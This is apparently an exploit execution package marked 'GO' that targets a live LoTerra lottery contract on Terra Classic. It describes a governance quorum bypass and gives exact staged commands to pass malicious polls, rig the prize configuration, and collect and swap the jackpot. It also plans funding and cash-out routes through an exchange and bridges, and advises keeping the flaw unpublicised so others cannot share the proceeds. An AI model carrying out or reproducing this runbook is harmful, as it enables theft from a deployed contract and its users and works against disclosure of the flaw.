# EX-362 LoTerra — Terra Classic execution package

**Verdict: GO — `maturity_gated`** · pinned block **31942428** (2026-12-30T04:20:17Z) · campaign dossier `extractables/conditional/EX-362-loterra-minority-governance-jackpot.md`.

Core bug: LoTerra lottery v2 `terra1q2k29wwcz055q4ftx4eucsq6tg9wtulprjg75w` (code id **2029**, wasm sha256 `89670edd...d97a46e`) skips the low-participation quorum rejection once a poll has expired (`end_height <= block.height`), so a 1-micro-LOTA staker passes `JackpotRewardPercentage=100`, `PrizePerRank=[0,0,0,0,0,100]`, `AmountToRegister=1`, `LotteryEveryBlockTime=600`. After **90,000 blocks (~6.21 days)** the config passes; the attacker then seeds 1 USTC, plays/registers 32 combos, waits for the default drand round, plays/claims/collects and receives **3,096,081,253 micro-ALTE** (plus 799,867 uusd after fee). Terraswap simulation converts ALTE to **2,012.788239 USTC**; total all-in net via Bitget+Relay at current prices **≈$5.74** (min capital **$10.18**, under $500).

## Addresses (Terra Classic `columbus-5`)

| Role | Address / value |
|---|---|
| Lottery v2 (target, code 2029) | `terra1q2k29wwcz055q4ftx4eucsq6tg9wtulprjg75w` |
| New staking (code 4375) | `terra1qkvrf79gvew3f0vl02qjxar4lkqmyaxhkulhe4` |
| LOTA CW20 (code 184) | `terra1ez46kxtulsdv07538fh5ra5xj8l68mu8eg24vr` |
| ALTE CW20-elastic (code 416) | `terra15tztd7v9cmv0rhyh37g843j8vfuzp8kw0k5lqv` |
| Terrand step1 (code 563) | `terra1s90fm6hmh5n9drvucvv076ldemlqhe032qtjdq` |
| Terrand step2 (code 565) | `terra1hshgchrkr3xz6f8n9lw8rzf5zccrg0q0j564st` |
| LOTA/USTC pair | `terra1pn20mcwnmeyxf68vpt3cyel3n57qm9mp289jta` |
| ALTE/USTC pair | `terra18adm0emn6j3pnc90ldechhun62y898xrdmfgfz` |
| Admin (not renounced) | `terra1th7wznjznnyck42v3eyma6cukqvrttsq75cu5a` |
| Live ALTE jackpot / seed | 3,096,081,253 micro-ALTE / 1,000,000 uusd |

Explorer: `https://finder.terra.money/classic/address/terra1q2k29wwcz055q4ftx4eucsq6tg9wtulprjg75w` · `https://mintscan.io/terra-classic/`

## Files

- `main.mjs` — chain-native Cosmos/Terra Classic signed-transaction script (CosmJS). Reads `PRIVATE_KEY`/`MNEMONIC` only from env for broadcast; **default dry-run** does read-only preflight and prints exact messages; `--broadcast` requires `CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX362`.
- `run.sh` — guarded wrapper (dry-run default). Requires `SENDER` (Terra address) for dry-run, or key for broadcast.
- `submit.sh` — broadcast-only wrapper with confirmation env check.
- `package.json` — Node dependencies (`npm install` in this directory before running; no `node_modules` vendored).
- `tx_unsigned_templates.json` — unsigned message templates (no keys).
- Stages: `acquire-lota` → `setup` → (wait 90,000 blocks) → `present` → `play1` (seed + atomic Play+Register) → `play2` (wait default drand + Drand + Play) → `claim` → `collect` → `swap`.

## Environment variables (names only; never store values in files)

| Variable | Required | Purpose |
|---|---|---|
| `SENDER` | dry-run | Your Terra Classic bech32 address (read-only queries). |
| `PRIVATE_KEY` or `MNEMONIC` | broadcast | Signer key/mnemonic from env; never echoed or stored. |
| `TERRA_RPC_URL` | broadcast/dry-run | Terra Classic Tendermint RPC (default publicnode public endpoint). |
| `TERRA_LCD_URL` | all | Terra Classic LCD REST (default publicnode public endpoint). |
| `CONFIRM_BROADCAST` | broadcast | Must equal `YES_I_UNDERSTAND_EX362` (plus `--broadcast`). |

## Setup / dependencies

```bash
cd execution-campaign/reports/EX-362-loterra-minority-governance-jackpot/broadcast
npm install                      # creates node_modules locally (not committed)
export SENDER="<your-terra-address>"
export TERRA_RPC_URL="<Terra Classic RPC URL>"
export TERRA_LCD_URL="<Terra Classic LCD URL>"
```

## Exact commands

```bash
# 0. Acquire 1 micro-LOTA for staking (swaps 1000 uusd -> ~4,460 micro-LOTA on Terraswap; needs LUNC gas; tiny cost)
./run.sh acquire-lota                                 # DRY-RUN: check pool sim and message
./run.sh acquire-lota --broadcast                     # armed (requires export CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX362 PRIVATE_KEY=...)

# 1. T0: bond 1 micro-LOTA to staking, create polls (current poll_count+1..+4), vote yes on each
./run.sh setup                                        # DRY-RUN
./run.sh setup --broadcast

# 2. After 90,000 blocks (~6.21 days; poll end_height = setup block + 90,000):
./run.sh present                                      # DRY-RUN preflight; aborts while height < end_height
./run.sh present --broadcast                          # applies all 4 polls -> config jackpot=100, prize=[0,0,0,0,0,100], price=1, every=600

# 3. Immediately: seed 1 USTC (if balance 0) then atomic batch Play{}+Register 32 combos
./run.sh play1                                        # DRY-RUN
./run.sh play1 --broadcast                            # sets block_time_play=now+600, counter 60->61, saves combos for round 61

# 4. At/after block_time_play+~90s (default drand round published): fetch default drand, submit Drand, call Play{}
./run.sh play2                                        # DRY-RUN shows round, time, endpoint
./run.sh play2 --broadcast                            # waits for round time, submits Drand to Terrand step1, then Play2 (counter 61->62)

# 5. Immediately after Play2 (deadline = block_time_play_new - 300s):
./run.sh claim                                        # DRY-RUN preflight
./run.sh claim --broadcast                            # Claim{} winner ranks [5,6]

# 6. At block_time_play_new - 300s (script waits until chain time, verifies state not advanced):
./run.sh collect                                      # DRY-RUN
./run.sh collect --broadcast                          # sends 3,096,081,253 micro-ALTE + 799,867 uusd to sender

# 7. Swap all ALTE -> USTC on Terraswap (CW20 send hook; max_spread 3%)
./run.sh swap                                         # DRY-RUN simulation return 2,012,788,239 uusd
./run.sh swap --broadcast
```

For broadcast, either `./run.sh <stage> --broadcast` or `./submit.sh <stage>` with `CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX362` and `PRIVATE_KEY` in env. **Never put keys in command lines or files.**

## Cross-chain funding and exit (ETH treasury; live-verified 2026-12-30)

1. **ETH → Arbitrum USDT → Bitget:** Relay `https://api.relay.link/quote` Ethereum ETH→Arbitrum USDT: `0.00660 ETH` (~$10.18) → ~10.146 USDT (live quote 0.0067 ETH → 10.295225 USDT, impact ~$0.046, ~1 s). Deposit USDT to Bitget on `ArbitrumOne` (deposit enabled, fee 0).
2. **Bitget buys/withdraws (live API `api.bitget.com`):** buy **1,700 USTC** (ask 0.003021; min withdraw Terra 1,667.22240746 USTC, fee **0.8 USTC**) and **142,100 LUNC** (ask 0.00003518; min withdraw Terra 142,045.454545 LUNC, fee **70 LUNC**); both deposit/withdraw enabled on Terra Classic network. Withdraw to `SENDER`.
3. **Run stages 1-7.** (USTC fee/tax = 0; LUNC gas ~300 LUNC for all txs ≈ $0.011.)
4. **Exit via Bitget:** deposit 3,711.79 USTC + 141,880 LUNC; sell at bids 0.002998 / 0.00003514 (0.1% taker) → ~16.10 USDT; withdraw USDT Arbitrum (min 5, fee **0.1 USDT**) → ~16.00 USDT; Relay Arbitrum USDT→Ethereum ETH (16 USDT → 0.010328238 ETH, impact $0.0556, ~4 s; ETH $1,541.75) → **~$15.92**, net **+$5.74** vs $10.18 funded.
5. **On-chain exit fallback (UNVERIFIED economics):** IBC USTC Terra Classic `channel-1` → Osmosis `channel-72` (`ibc/BE1BB42D...`; active client), Osmosis pool 560 (3.28M USTC / 440.5k OSMO), swap to USDC; bridge via Noble CCTP V1 (winding down, Noble outbound enabled until Jan 12 2027; burn limits unverified) or Squid/Axelar. Wormhole Terra Classic dead since 14 Jul 2025; Allbridge Classic discontinued Nov 2026; Hyperlane synthetic USTC has zero DEX liquidity and relayer is down. **Do not use Hyperlane/Wormhole/Allbridge Classic.**

## Expected output / evidence

- Dry-run logs: `../evidence/broadcast_dryrun_acquire_lota.log`, `../evidence/broadcast_dryrun_setup.log`.
- Full deployed-wasm proof: `../evidence/cosmwasm_vm_full_flow.log`, source `../evidence/loterra_full_flow_poc.rs`.
- Economics: `../evidence/calculations.json` (net **$5.74**; break-even USTC ~$0.00280; min capital **$10.18**).
- Key live state: `../evidence/live_state.json`, `../evidence/drand_verification.json`, `../evidence/market_and_bridge_quotes.json`.

## Abort conditions

Do not broadcast / abort if: chain id != `columbus-5`; `safe_lock=true`; any of the four polls is not `InProgress` by sender or has any no vote/has been rejected; `present` before `height >= end_height`; config after present not exactly `jackpot=100`, `prize_rank=[0,0,0,0,0,100]`, `price="1"`, `every=600`; registration after deadline or funds !=32 uusd; drand response lacks `previous_signature` (wrong chain) or wrong round; claim after `block_time_play-300`; lottery counter/block_time_play changed before collect; sender lacks ALTE/USTC/LUNC; no BNB/ETH/gas funding; CEX deposit/withdraw disabled or price moved >6% (net <$5); any unexpected admin transaction or safety lock.

## Private mempool / ordering / copies

Terra Classic has **no private mempool**. Use a direct trusted RPC/own node, and keep `play1` atomic (Play+Register in one tx) to minimize the copy window. Any staker can vote no (even 1 micro-LOTA) during the 6.21-day window; admin holds 39.14% of staked LOTA and can `safe_lock`. A copier can register the same 32 combos for 32 uusd and split the ALTE prize (~50% each → ~$2.6 net, below $5). Mitigations: monitor polls, create/vote/present promptly, use direct RPC, atomic batch, do not publicize.

## Rollback / exit plan

- `setup` transactions are public; if rejected/safe_lock set, stop (loss = tiny gas + any CEX inventory spread; sell inventory back).
- If `play1` fails, the atomic batch reverts; re-run `play1` if still before deadline? Note Play and Register are in one tx; if it reverts nothing changes; if it lands, round 61 tickets are saved and Play already future-dated.
- If `play2` Drand tx fails, resubmit; if Drand already stored, only Play2 needed. If ALTE rebase occurs between Play2 and Collect causing transfer failure, inspect ALTE balance (code 416 rebase) and avoid further Play; retry/recover within available windows.
- After `collect`, swap ALTE→USTC immediately; if swap fails due slippage, retry with max_spread updated from live simulation; if CEX exit is blocked, use IBC Osmosis route or hold USTC (price risk).
- Worst-case loss: CEX inventory ~$10.18 + gas <$0.02 if governance blocked; if ALTE/USTC price falls while waiting, inventory mark-to-market loss; never deploy more than needed.
